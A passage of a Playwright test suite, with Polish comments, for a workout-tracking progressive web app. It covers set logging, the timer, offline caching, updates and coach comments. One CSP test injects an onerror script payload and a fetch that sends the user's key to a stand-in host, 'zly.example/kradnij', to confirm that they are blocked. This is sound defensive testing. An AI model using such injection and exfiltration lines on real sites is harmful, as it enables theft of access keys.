  for (const s of [1, 2, 3]) await p.click(`.set[data-o="1"][data-s="${s}"] .ok`);
  assert.equal(await p.isHidden('[data-all="1"]'), true);                        // wszystko odhaczone ręcznie → przycisk znika
  await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.click('.set[data-o="1"][data-s="2"] .ok');   // ✓ → ✕ → puste
  assert.equal(await p.isVisible('[data-all="1"]'), true);
  const before = calls.filter(c => c.fn === 'logSet').length;
  await p.click('[data-all="1"]'); await p.waitForTimeout(100);
  assert.equal(await p.textContent('#toast'), 'Zapisano 1 serię.');
  assert.equal(calls.filter(c => c.fn === 'logSet').length, before + 1);
  assert.equal(await p.isHidden('[data-all="1"]'), true);
  // U25: zaraz potem jedno pytanie „Jak ciężko było?”; Średnio = RPE 8 na tej serii
  assert.match(await p.textContent('.allq[data-allq="1"] p'), /Jak ciężko było\? Jedna ocena dla 1 serii/);
  await p.click('.allq[data-allq="1"] [data-q="S"]');
  const rs = (await callsOf(calls, 'logSet', before + 2)).slice(-1)[0];
  assert.deepEqual([rs.set, String(rs.rpe), rs.done], [2, '8', true]);
  assert.equal(await p.$('.allq'), null);
  await p.reload(); await p.waitForSelector('.set[data-o="1"]');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Czas treningu: przypadkowy start 2 h wcześniej → liczy od pierwszej zapisanej serii; „Licz czas od teraz”; ręczna poprawka minut', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: PRO });
  await p.clock.install({ time: new Date('2026-10-06T14:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.fill('.set[data-o="1"][data-s="1"] .kg', '55');                        // przypadkowe dotknięcie pola: czas rusza
  await p.clock.fastForward(2 * 3600 * 1000); await p.clock.runFor(1100);
  assert.match(await p.textContent('#stats .clock'), /^2:00:0\d$/);
  await p.click('.set[data-o="1"][data-s="1"] .ok');                             // pierwsza seria po 2 h
  assert.equal(await p.textContent('#toast'), 'Czas treningu liczę od teraz.');
  await p.clock.runFor(1100);
  assert.match(await p.textContent('#stats .clock'), /^00:0[0-2]$/);
  await p.clock.fastForward(40 * 60000);
  await p.click('.set[data-o="1"][data-s="2"] .ok');                             // kolejne serie już nie zerują
  await p.clock.runFor(1100);
  assert.match(await p.textContent('#stats .clock'), /^40:0\d$/);
  // ręczne „Licz czas od teraz”: dwa dotknięcia
  await p.click('#t-reset'); assert.match(await p.textContent('#t-reset'), /Na pewno/);
  await p.click('#t-reset'); await p.clock.fastForward(5 * 60000); await p.clock.runFor(1100);
  assert.match(await p.textContent('#stats .clock'), /^05:0\d$/);
  await endSess(p); await p.waitForTimeout(0); await p.clock.runFor(300);
  assert.equal((await callsOf(calls, 'logSession', 1))[0].minutes, 5);
  // po zapisaniu: poprawka minut ręcznie
  await p.click('#sheet [data-close]');                                          // okno „Trening zrobiony”
  await p.waitForSelector('#smin'); assert.equal(await p.inputValue('#smin'), '5');
  assert.equal(await p.$('#t-reset'), null);
  await p.fill('#smin', '62'); await endSess(p); await p.clock.runFor(300);
  assert.equal(calls.filter(c => c.fn === 'logSession').pop().args[0].minutes, 62);
  assert.deepEqual(await a11y(p), []);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- punkt 6 przeglądu v80: zdjęcia i opis zamiast pustego miejsca ---
test('„Jak wykonać” bez filmu: dwa zdjęcia i 4 kroki po polsku (nazwa z bazy z serwera albo z planu), film ma pierwszeństwo', async () => {
  for (const scheme of ['light', 'dark']) {
    const mine = [1, 2];   // w każdej jednostce: 1 = nazwa z bazy z serwera (fx), 2 = nazwa z planu, reszta z filmem
    const data = Object.assign({}, PROG, { plan: PROG.plan.map(r => Object.assign({}, r,
      r.order === 1 ? { infos: [], fx: ['Goblet Squat'] } : r.order === 2 ? { name: 'Barbell Curl', infos: [], fx: [] } : { infos: [{ n: 'X', u: 'https://example.test/x' }] })) });
    const { ctx, p } = await page([], false, { data, scheme });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set', { state: 'attached' });
    await p.waitForSelector("[data-fx]");
    assert.deepEqual(await p.$$eval('[data-fx]', b => b.map(x => x.dataset.fx).sort()), mine.slice(0, 2).map(String).sort());
    assert.equal(await p.$$eval('a.inf', a => a.length), await p.$$eval('.card[data-card]', c => c.length) - 2, 'film z bazy zostaje linkiem');
    await p.click(`[data-fx="${mine[0]}"]`); await p.waitForSelector('#sheet .fxk');
    await p.waitForFunction(() => [...document.querySelectorAll('.fxi img')].every(i => i.complete && i.naturalWidth > 0));
    assert.equal(await p.$$eval('.fxi img', i => i.length), 2);
    assert.match(await p.textContent('#sheet'), /Goblet Squat.*Trzymaj kettla albo hantlę przy klatce/s);
    assert.equal(await p.$$eval('.fxk li', l => l.length), 4);
    assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= 390));
    assert.deepEqual(await a11y(p), []);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'jak-wykonac-zdjecia-' + (scheme === 'dark' ? 'ciemny' : 'jasny') + '.png') }); }
    await p.click('#sheet [data-close]');
    await p.click(`[data-fx="${mine[1]}"]`); await p.waitForSelector('#sheet .fxk');
    assert.match(await p.textContent('#sheet'), /sztanga podchwytem na szerokość barków/);
    assert.deepEqual(p.external, []); assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

// --- v3 PR 3: zakładka Ćwiczenia – instruktaż i partie ---
test('Ćwiczenia: „Jak wykonać” z linkiem z bazy, kompleks z filmem każdej części, serie twarde na partię w Postęp → Objętość', async () => {
  const data = Object.assign({}, PROG, { cfg: Object.assign({}, PROG.cfg, { swap: true }), parts: { 'przysiad tylny': ['nogi'], 'rwanie': ['całe ciało'] },
    plan: PROG.plan.map(r => Object.assign({}, r, r.name === 'Przysiad tylny' ? { infos: [{ n: 'Back Squat', u: 'https://example.test/przysiad' }], parts: ['nogi'] }
      : { infos: [{ n: 'Hang Snatch', u: 'https://example.test/hs' }, { n: 'Overhead Squat', u: 'https://example.test/ohs' }], parts: ['całe ciało'] })) });
  const { ctx, p } = await page([], false, { data });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  const inf = () => p.$$eval('a.inf', a => a.map(x => [x.getAttribute('href'), x.target, x.rel, x.textContent.trim() || x.getAttribute('aria-label'), Math.round(x.getBoundingClientRect().height) >= 44]));
  assert.deepEqual(await inf(), [['https://example.test/przysiad', '_blank', 'noopener', 'Jak wykonać: Przysiad tylny', true]]);   // jeden film = ikona-link w nagłówku
  await p.click('[data-inf]');                                                    // kompleks: lista z filmem każdej części
  assert.deepEqual((await inf()).slice(1), [['https://example.test/hs', '_blank', 'noopener', 'Hang Snatch', true], ['https://example.test/ohs', '_blank', 'noopener', 'Overhead Squat', true]]);
  await p.click('#sheet [data-close]');
  // ikony nagłówka w tym samym miejscu w każdej karcie, niezależnie od długości nazwy i od tego, czy jest film
  const xs = await p.$$eval('.card[data-card] .more', b => b.map(x => Math.round(x.getBoundingClientRect().left)));
  assert.equal(new Set(xs).size, 1);
  await p.click('[data-more="1"]'); await p.click('#sheet [data-swap="1"]'); await p.click('#sheet [data-to]'); await p.click('#sheet [data-why="Brak sprzętu"]'); await p.click('#sw-ok');
  assert.equal((await p.$$('a.inf')).length, 0); assert.equal((await p.$$('[data-inf]')).length, 1);                                 // po zamianie instruktaż oryginału znika
  await p.click('[data-unswap="1"]');
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="obj"]');
  const hp = await p.$$eval('.hp', r => r.map(x => [x.querySelector('span').textContent, x.querySelector('.hpb').getAttribute('aria-label')]));
  assert.deepEqual(hp.map(x => x[0]).sort(), ['całe ciało', 'nogi']);
  assert.match(hp.find(x => x[0] === 'nogi')[1], /^nogi: \d+ serii twardych, średnio [\d,]+$/);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('.hp', e => e.scrollIntoView({ block: 'center' })); await p.screenshot({ path: path.join(SCREENS, 'partie.png') }); }
  assert.deepEqual(p.external, []); assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('offline: czcionki i lib.js z pamięci service workera', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.evaluate(() => navigator.serviceWorker.ready);
  const cached = await p.evaluate(async () => { const c = await caches.open((await caches.keys())[0]); return (await c.keys()).map(r => new URL(r.url).pathname); });
  for (const f of ['/lib.js', '/fonts/big-shoulders-display-latin-wght-normal.woff2', '/fonts/instrument-sans-latin-ext-wght-normal.woff2'])
    assert.ok(cached.includes(f), 'w pamięci: ' + f);
  await ctx.close();
});

// W1 przeglądu dostępności (3.12): przy słabym zasięgu „sieć najpierw” czekała na każdy plik (start 72 s)
const swPub = v => fs.readFileSync(path.join(WEB, 'sw.js'), 'utf8').replace("const VERSION = 'dev';", "const VERSION = '" + v + "';");   // jak pages.yml
const swReady = async p => { await p.evaluate(() => navigator.serviceWorker.ready); if (!(await p.evaluate(() => !!navigator.serviceWorker.controller))) await p.reload(); await p.waitForFunction(() => !!navigator.serviceWorker.controller); };
test('słaby zasięg: aplikacja startuje z pamięci telefonu, sieć nie blokuje plików', async () => {
  SRV.ovr = { '/sw.js': swPub('v1-test') };
  const { ctx, p } = await page([]);
  try {
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]'); await swReady(p);
    SRV.slow = 8000; SRV.hits = [];   // każdy plik ze strony odpowiada po 8 s
    const t0 = Date.now();
    await p.reload({ waitUntil: 'commit' }); await p.waitForSelector('.set[data-o="1"]', { timeout: 4000 });
    const ms = Date.now() - t0;
    assert.ok(ms < 3000, 'start ' + ms + ' ms (dawniej 8 s × każdy plik)');
    assert.deepEqual(SRV.hits.filter(h => h !== '/sw.js'), [], 'pliki aplikacji bez sieci (sprawdzana tylko nowa wersja sw.js)');
    // adres z kluczem nie trafia do pamięci telefonu jako osobny wpis
    const keys = await p.evaluate(async () => { const c = await caches.open((await caches.keys())[0]); return (await c.keys()).map(r => r.url); });
    assert.deepEqual(keys.filter(u => /[?&]k=/.test(u)), []);
  } finally { SRV.slow = 0; SRV.ovr = {}; await ctx.close(); }
});

test('nowa publikacja dociera: nowa VERSION w sw.js = komplet świeżych plików, stara pamięć usunięta', async () => {
  SRV.ovr = { '/sw.js': swPub('v1-test') };
  const { ctx, p } = await page([]);
  try {
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]'); await swReady(p);
    // bez publikacji ta sama wersja z pamięci, nawet gdy plik na serwerze się zmienił
    const html = fs.readFileSync(path.join(WEB, 'index.html'), 'utf8');
    SRV.ovr['/index.html'] = SRV.ovr['/'] = html.replace('</body>', '<i id="nowa-wersja" hidden></i></body>');
    await p.reload(); await p.waitForSelector('.set[data-o="1"]');
    assert.equal(await p.$('#nowa-wersja'), null);
    // numer wersji w Pomocy (z service workera)
    await p.click('#help-b'); await p.waitForFunction(() => /v1-test/.test((document.querySelector('#sheet [data-ver]') || {}).textContent || ''));
    await p.evaluate(() => closeSheet());
    // publikacja: nowa VERSION → przeglądarka pobiera nowy sw.js, on komplet plików do nowej pamięci i czeka (3.12, U4: bez cichej podmiany)
    SRV.ovr['/sw.js'] = swPub('v2-test');
    await p.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update(); });
    await p.waitForSelector('#nv:not([hidden])');                                // pasek „Jest nowa wersja · Odśwież”
    const keys = () => p.evaluate(async () => (await caches.keys()).filter(k => /^trening-/.test(k)).sort().join());   // bez pamięci zwierzaka, która zostaje
    assert.equal(await keys(), 'trening-v1-test,trening-v2-test', 'nowa wersja czeka, stara jeszcze działa');
    assert.equal(await p.$('#nowa-wersja'), null);
    // przy otwartej klawiaturze pasek znika (nie zasłania wpisywania)
    await p.focus('.set[data-o="1"][data-s="1"] .kg'); assert.equal(await p.isVisible('#nv'), false);
    await p.evaluate(() => document.activeElement.blur()); await p.waitForSelector('#nv:not([hidden])');
    await Promise.all([p.waitForEvent('load'), p.click('#nv-go')]);
    await p.waitForSelector('.set[data-o="1"]');
    assert.ok(await p.$('#nowa-wersja'), 'nowa wersja po „Odśwież”');
    for (let i = 0; i < 100 && (await keys()) !== 'trening-v2-test'; i++) await p.waitForTimeout(100);
    assert.equal(await keys(), 'trening-v2-test', 'stara pamięć usunięta');
    // bez dotknięcia paska: nowa wersja wchodzi sama przy następnym otwarciu
    SRV.ovr['/index.html'] = SRV.ovr['/'] = html.replace('</body>', '<i id="wersja-3" hidden></i></body>');
    SRV.ovr['/sw.js'] = swPub('v3-test');
    await p.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update(); });
    await p.waitForSelector('#nv:not([hidden])'); await p.click('#nv-x'); assert.equal(await p.isVisible('#nv'), false);
    await p.reload(); await p.waitForSelector('#wersja-3', { state: 'attached', timeout: 15000 });
    assert.deepEqual(p.errors, []);
  } finally { SRV.ovr = {}; await ctx.close(); }
});
test('zwierzak bez sieci: rysunki formy w osobnej pamięci, która zostaje po nowej wersji; brak pliku = puste miejsce', async () => {
  SRV.ovr = { '/sw.js': swPub('v1-test') };
  const { ctx, p } = await page([], false, { data: PROG });
  try {
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]'); await swReady(p);
    await p.reload(); await p.waitForSelector('.set[data-o="1"]');                 // stronę obsługuje już service worker
    const pets = () => p.evaluate(async () => (await (await caches.open('zwierzaki-1')).keys()).map(r => r.url.split('/').pop()).sort());
    for (let i = 0; i < 100 && (await pets()).length < 6; i++) await p.waitForTimeout(100);
    const have = await pets(); assert.ok(have.length >= 6 && have.every(f => /^mis-\d{3}-[a-z-]+\.webp$/.test(f)), have.join());
    SRV.ovr['/sw.js'] = swPub('v2-test');
    await p.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update(); });
    await p.waitForSelector('#nv:not([hidden])'); await Promise.all([p.waitForEvent('load'), p.click('#nv-go')]); await p.waitForSelector('.set[data-o="1"]');
    for (let i = 0; i < 100 && await p.evaluate(() => caches.has('trening-v1-test')); i++) await p.waitForTimeout(100);
    assert.equal(await p.evaluate(() => caches.has('trening-v1-test')), false);
    have.forEach(f => assert.ok(f)); assert.deepEqual((await pets()).filter(f => have.includes(f)), have, 'rysunki zostały po nowej wersji');
    await ctx.setOffline(true);
    const form = +have[0].slice(4, 7), show = f => p.evaluate(f => { openSheet(ZWIERZAK.html(f, ['przysiad'])); ZWIERZAK.play(document.querySelector('#sheet')); }, f);
    await show(form); await p.waitForFunction(() => { const i = document.querySelector('#sheet .zwk img'); return i.complete && i.naturalWidth > 0; });
    assert.equal(await p.$eval('#sheet .zwk', e => e.hidden), false);
    await show(form === 45 ? 40 : 45); await p.waitForSelector('#sheet .zwk[hidden]', { state: 'attached' });
  } finally { SRV.ovr = {}; await ctx.close(); }
});

test('nowa publikacja po starym sw.js bez paska „Jest nowa wersja”: wchodzi od razu jak dawniej', async () => {
  const old = swPub('v1-stary').replace('c.put(PROMPT, new Response(\'1\'))', 'Promise.resolve()');   // jak sw.js sprzed 3.12: bez znacznika PROMPT
  assert.notEqual(old, swPub('v1-stary'));
  SRV.ovr = { '/sw.js': old };
  const { ctx, p } = await page([]);
  try {
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]'); await swReady(p);
    SRV.ovr['/sw.js'] = swPub('v2-test');
    await p.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); await r.update(); });
    const keys = () => p.evaluate(async () => (await caches.keys()).filter(k => /^trening-/.test(k)).join());   // bez pamięci zwierzaka, która zostaje
    for (let i = 0; i < 100 && (await keys()) !== 'trening-v2-test'; i++) await p.waitForTimeout(100);
    assert.equal(await keys(), 'trening-v2-test', 'bez czekania: stara wersja nie umie pokazać paska');
  } finally { SRV.ovr = {}; await ctx.close(); }
});

test('blokada obcych skryptów (CSP, punkt 14 przeglądu v80): bez skryptów w HTML, wstrzyknięty kod i obcy adres zablokowane', async () => {
  const html = fs.readFileSync(path.join(WEB, 'index.html'), 'utf8');
  assert.deepEqual(html.match(/<script(?![^>]*\ssrc=)[^>]*>/g), null, 'index.html bez skryptów w treści');
  assert.doesNotMatch(html, /\son[a-z]+=["']/, 'bez onclick= i podobnych w HTML');
  const csp = html.match(/http-equiv="Content-Security-Policy" content="([^"]+)"/)[1];
  assert.match(csp, /script-src 'self';/); assert.doesNotMatch(csp, /script-src[^;]*unsafe/);
  const sw = fs.readFileSync(path.join(WEB, 'sw.js'), 'utf8');
  ['app.js', 'intro.js', 'tokens.css', 'app.css', 'para.css'].forEach(f => assert.match(sw, new RegExp("'" + f.replace('.', '\\.') + "'"), 'w pamięci telefonu: ' + f));
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const r = await p.evaluate(async () => {
    document.body.insertAdjacentHTML('beforeend', '<img src="data:," onerror="window.__wstrzykniete = 1" alt="">');
    const s = document.createElement('script'); s.textContent = 'window.__skrypt = 1'; document.body.appendChild(s);
    await new Promise(res => setTimeout(res, 300));
    let obcy = 'wysłane'; try { await fetch('https://zly.example/kradnij?k=kabc', { mode: 'no-cors' }); } catch (e) { obcy = 'zablokowane'; }
    return [window.__wstrzykniete, window.__skrypt, obcy];
  });
  assert.deepEqual(r, [undefined, undefined, 'zablokowane']);
  assert.ok(p.errors.length >= 2 && p.errors.every(e => /Content Security Policy/.test(e)), JSON.stringify(p.errors));
  await ctx.close();
});

test('PWA: manifest i service worker', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForTimeout(500);
  const m = await p.evaluate(async () => (await fetch(document.querySelector('link[rel=manifest]').href)).json());
  assert.equal(m.display, 'standalone'); assert.ok(m.icons.some(i => i.sizes === '512x512'));
  assert.ok(await p.evaluate(async () => !!(await navigator.serviceWorker.ready)));   // czeka na rejestrację zamiast zgadywać czas
  await ctx.close();
});

// --- v4: komentarze trenera ---
test('Komentarze trenera: karta z nowymi, „Przeczytane”, zakładka Trener z wszystkimi, kropka w menu, zmieniony komentarz wraca', async () => {
  const mk = txt => Object.assign({}, PROG, { logs: PROG.logs.map((l, i) => i === 0 ? Object.assign({}, l, { komentarz_dysk: txt }) : l),
    sessions: PROG.sessions.map((s, i) => i === 0 ? Object.assign({}, s, { komentarz_trenera: 'Dobry trening <b>!</b>' }) : s) });
  const { ctx, p } = await page([], false, { data: mk('0:15 Łokcie wyżej\nOgólnie dobrze') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.cnote');
  assert.match(await p.textContent('.cnote.cn1 #cn-open'), /Trener skomentował\s*2 nowe komentarze · dotknij, żeby przeczytać/);   // przed pierwszą serią: jedna linia
  assert.equal(await p.$('.cnote .cn-l'), null);
  await notesOpen(p);
  assert.equal(await p.$eval('.cnote h3', e => e.textContent), 'Trener skomentował');
  const items = await p.$$eval('.cnote .cn-l li', li => li.map(x => [x.querySelector('.cn-h').textContent.replace(/ · \d\d\.\d\d$/, ''), [...x.querySelectorAll('p')].map(q => q.textContent)]));
  assert.deepEqual(items.sort(), [['Przysiad tylny · seria 1', ['0:15 Łokcie wyżej', 'Ogólnie dobrze']], ['Trening T1', ['Dobry trening <b>!</b>']]]);   // treść jako tekst, nie HTML
  assert.equal(await p.$eval('.cnote .cn-t', e => e.textContent), '0:15');
  assert.ok(await p.$('#nav [data-tab="trener"] .nd'));                         // kropka: są nieprzeczytane
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'komentarze.png') }); }
  await p.click('#cn-ok');
  assert.equal(await p.$('.cnote'), null);
  assert.equal(await p.$('#nav [data-tab="trener"] .nd'), null);
  await p.click('#nav [data-tab="trener"]');
  assert.equal(await p.$eval('#title', e => e.textContent), 'Trener');
  assert.equal((await p.$$('#trener .cn-l li')).length, 2);
  assert.equal(await p.$('#trener .cw-new'), null);                              // przeczytane wcześniej: bez „NOWE”
  // komentarz do całego treningu na początku jednostki, potem serie
  assert.deepEqual(await p.$$eval('#trener .cn-l li .cn-h', h => h.map(x => x.textContent)), ['Trening T1', 'Przysiad tylny · seria 1']);
  assert.deepEqual(await a11y(p), []);
  await ctx.close();
  // nowy komentarz: kropka, wejście w zakładkę = „NOWE” do wyjścia, potem przeczytane
  const t3 = await page([], false, { data: mk('0:20 Kolana na zewnątrz') });
  await t3.p.goto(base + '?k=kabc'); await t3.p.waitForSelector('.cnote'); await notesOpen(t3.p);
  await t3.p.click('#cn-all');
  assert.equal(await t3.p.$eval('#title', e => e.textContent), 'Trener');
  assert.equal((await t3.p.$$('#trener .cw-new')).length, 2);
  assert.equal(await t3.p.$('#nav [data-tab="trener"] .nd'), null);
  for (const dark of [false, true]) {
    await t3.p.emulateMedia({ colorScheme: dark ? 'dark' : 'light' });
    if (process.env.SCREENS !== '0') await t3.p.screenshot({ path: path.join(SCREENS, 'trener-' + (dark ? 'ciemny' : 'jasny') + '.png') });
  }
  await t3.p.click('#nav [data-tab="trening"]'); await t3.p.click('#nav [data-tab="trener"]');
  assert.equal(await t3.p.$('#trener .cw-new'), null);
  await t3.p.reload(); await t3.p.waitForSelector('.set');                      // przeczytane zostają przeczytane
  assert.equal(await t3.p.$('.cnote'), null);
  assert.deepEqual(t3.p.external, []); assert.deepEqual(t3.p.errors, []);
  await t3.ctx.close();
  const t2 = await page([], false, { data: PROG });                             // bez komentarzy: nic się nie pojawia
  await t2.p.goto(base + '?k=kabc'); await t2.p.waitForSelector('.set');
  assert.deepEqual([await t2.p.$('.cnote'), await t2.p.$('#nav [data-tab="trener"] .nd')], [null, null]);
  await t2.p.click('#nav [data-tab="trener"]');
  assert.match(await t2.p.$eval('#trener', e => e.textContent), /Tu pojawią się komentarze/);
  await t2.ctx.close();
});

// 1.12: „Przeczytane” także na serwerze (Klienci AB, readNotes → cfg.cnRead): Safari i aplikacja z ekranu głównego na iPhonie
// mają osobne pamięci, a link z maila otwiera Safari; odpowiedź i film z komentarza też = przeczytane; „Widok klienta” nic nie oznacza
test('Komentarze trenera: przeczytane na serwerze widać na innym urządzeniu, odpowiedź = przeczytane, widok trenera nie oznacza', async () => {
  const data = Object.assign({}, PROG, { logs: PROG.logs.map((l, i) => i === 0 ? Object.assign({}, l, { komentarz_trenera: 'Łokcie wyżej' }) : l),
    sessions: PROG.sessions.map((s, i) => i === 0 ? Object.assign({}, s, { komentarz_trenera: 'Dobry trening' }) : s) });
  const calls = [], last = () => calls.filter(c => c.fn === 'readNotes').pop();   // atrapa serwera pamięta ostatnią listę (Klienci AB)
  const a = await page(calls, false, { data: () => last() ? Object.assign({}, data, { cfg: Object.assign({}, data.cfg, { cnRead: last().args[0] }) }) : data });
  await a.p.goto(base + '?k=kabc'); await a.p.waitForSelector('.cnote');
  assert.equal(calls.filter(c => c.fn === 'readNotes').length, 0, 'bez przeczytanych nic nie idzie na serwer');
  await notesOpen(a.p); await a.p.click('#cn-ok');
  await a.p.waitForFunction(() => !document.querySelector('.cnote'));
  const sent = calls.filter(c => c.fn === 'readNotes');
  assert.equal(sent.length, 1); assert.equal(sent[0].key, 'kabc');
  const keys = sent[0].args[0];
  assert.equal(keys.length, 2); assert.ok(keys.every(k => /^[LS]\|/.test(k)));
  await a.p.reload(); await a.p.waitForSelector('.set');
  assert.equal(calls.filter(c => c.fn === 'readNotes').length, 1, 'serwer zna już listę: bez ponownego wysyłania');
  assert.deepEqual(a.p.errors, []);
  await a.ctx.close();
  // inne urządzenie (pusta pamięć), serwer zna przeczytane: bez karty i bez kropki
  const b = await page([], false, { data: Object.assign({}, data, { cfg: Object.assign({}, data.cfg, { cnRead: keys }) }) });
  await b.p.goto(base + '?k=kabc'); await b.p.waitForSelector('.set');
  assert.deepEqual([await b.p.$('.cnote'), await b.p.$('#nav [data-tab="trener"] .nd')], [null, null]);
  await b.ctx.close();
  // odpowiedź na komentarz = przeczytany (kropka znika dopiero, gdy wszystkie przeczytane)
  const c2 = [], c = await page(c2, false, { data: Object.assign({}, data, { sessions: PROG.sessions }) });
  await c.p.goto(base + '?k=kabc'); await c.p.waitForSelector('.cnote'); await notesOpen(c.p);
  assert.ok(await c.p.$('#nav [data-tab="trener"] .nd'));
  await c.p.click('.cnote [data-rep-ed]'); await c.p.fill('.cnote .cn-ed textarea', 'Dzięki'); await c.p.click('.cnote [data-rep-go]');
  await c.p.waitForFunction(() => !document.querySelector('#nav [data-tab="trener"] .nd'));
  assert.equal(c2.filter(x => x.fn === 'readNotes').length, 1);
  await c.ctx.close();
  // „Widok klienta” na urządzeniu trenera: wejście w zakładkę Trener nie oznacza u klienta
  const d2 = [], d = await page(d2, false, { data });
  await d.ctx.addInitScript(() => { try { localStorage.setItem('tr_dev', '1'); localStorage.setItem('tr_own', 'k0123456789a'); } catch (e) {} });
  await d.p.goto(base + '?k=kabc'); await d.p.waitForSelector('.card');
  assert.ok(await d.p.evaluate(() => document.body.classList.contains('view')));
  await d.p.click('#nav [data-tab="trener"]'); await d.p.click('#nav [data-tab="trening"]'); await d.p.waitForTimeout(200);
  assert.equal(d2.filter(x => x.fn === 'readNotes').length, 0);
  await d.ctx.close();
});

// 5.12: przeczytane z odpowiedzią albo starsze niż 2 tyg. w zwiniętej karcie „Archiwum” na dole (lib noteArch)
test('Komentarze trenera: archiwum przeczytanych na dole, nowe i bez odpowiedzi na górze, „Wszystko przeczytane”', async () => {
  const L = require('../web/lib.js'), n7 = PROG.sessions.length - 1;            // tydzień 7 = ostatni zrobiony (8 dni temu)
  const logs = PROG.logs.map(l => l.id === 'robert|7|T1|1|1' ? Object.assign({}, l, { komentarz_trenera: 'Kolana na zewnątrz' })
    : l.id === 'robert|1|T1|1|1' ? Object.assign({}, l, { komentarz_trenera: 'Stary bez odpowiedzi' }) : l);
  const ses = PROG.sessions.map((s, i) => i === n7 - 1 ? Object.assign({}, s, { komentarz_trenera: 'Lżejszy tydzień ok', odpowiedz_klienta: 'Ok', odpowiedz_at: s.data }) : s);
  const read = L.coachNotes(logs, ses).map(n => n.key);
  const mk = (sess, cnRead) => Object.assign({}, PROG, { logs, sessions: sess, cfg: Object.assign({}, PROG.cfg, { cnRead }) });
  const { ctx, p } = await page([], false, { data: mk(ses, read) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="trener"]'); await p.waitForSelector('#trener #cn-arch');
  const top = await p.$$eval('#trener > details.cw:not(.cw-ar) .cn-l li p', a => a.map(e => e.textContent));
  assert.deepEqual(top, ['Kolana na zewnątrz']);                                 // przeczytany bez odpowiedzi z 8 dni: na górze
  assert.equal(await p.$eval('#cn-arch', d => d.open), false);
  assert.match(await p.textContent('#cn-arch summary'), /Archiwum\s*2 komentarze · przeczytane/);
  assert.deepEqual(await p.$$eval('#cn-arch .cn-l li p', a => a.map(e => e.textContent)), ['Lżejszy tydzień ok', 'Ok', 'Stary bez odpowiedzi']);
  await p.click('#cn-arch summary');
  assert.equal(await p.$$eval('#cn-arch details.cw.in', d => d.every(x => !x.open)), true);   // tygodnie w archiwum zwinięte
  assert.deepEqual(await a11y(p), []);
  for (const dark of [false, true]) {
    await p.emulateMedia({ colorScheme: dark ? 'dark' : 'light' });
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'trener-archiwum-' + (dark ? 'ciemny' : 'jasny') + '.png') }); }
  }
  assert.deepEqual(p.errors, []);
  await ctx.close();
  // wszystko przeczytane i z odpowiedzią: „Wszystko przeczytane” zamiast starego komentarza na górze
  const lg2 = logs.map(l => l.komentarz_trenera ? Object.assign({}, l, { odpowiedz_klienta: 'Dzięki', odpowiedz_at: l.data }) : l);
  const t2 = await page([], false, { data: Object.assign(mk(ses, read), { logs: lg2 }) });
  await t2.p.goto(base + '?k=kabc'); await t2.p.waitForSelector('.set');
  await t2.p.click('#nav [data-tab="trener"]'); await t2.p.waitForSelector('#trener .cw-ok');
  assert.match(await t2.p.textContent('#trener .cw-ok'), /Wszystko przeczytane/);
  assert.equal(await t2.p.$$eval('#trener > details.cw:not(.cw-ar)', d => d.length), 0);
  assert.match(await t2.p.textContent('#cn-arch summary'), /3 komentarze/);
  await t2.ctx.close();
  // nowy (nieprzeczytany) z odpowiedzią zostaje na górze z „NOWE”
  const t3 = await page([], false, { data: mk(ses, []) });
  await t3.p.goto(base + '?k=kabc'); await t3.p.waitForSelector('.set');
  await t3.p.click('#nav [data-tab="trener"]'); await t3.p.waitForSelector('#trener .cw-new');
  assert.equal(await t3.p.$('#cn-arch'), null);
  assert.equal(await t3.p.$$eval('#trener .cw-new', a => a.length), 3);
  await t3.ctx.close();
});

test('Film z komentarza trenera: ▶ Film i chwile otwierają odtwarzacz (filmPart kawałkami), przewijanie, bez sieci komunikat', async () => {
  const FILMB = fs.readFileSync(path.join(__dirname, 'fixtures', 'film.webm')), half = Math.ceil(FILMB.length / 2);
  const data = Object.assign({}, PROG, { logs: PROG.logs.map((l, i) => i === 0 ? Object.assign({}, l, { komentarz_trenera: '0:01,5 Kolano do środka\nBez czasu', film_link: 'https://drive.google.com/file/d/abcdefghijklmnopqrstuv/view' }) : l) });
  const calls = [], api = b => b.fn === 'filmPart' ? { b64: FILMB.subarray(b.args[0].start, b.args[0].start + half).toString('base64'), start: b.args[0].start, size: FILMB.length, type: 'video/webm' } : null;
  const { ctx, p } = await page(calls, false, { data, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.cnote'); await notesOpen(p);
  assert.equal((await p.textContent('.cnote .cn-fb')).trim(), 'Film');
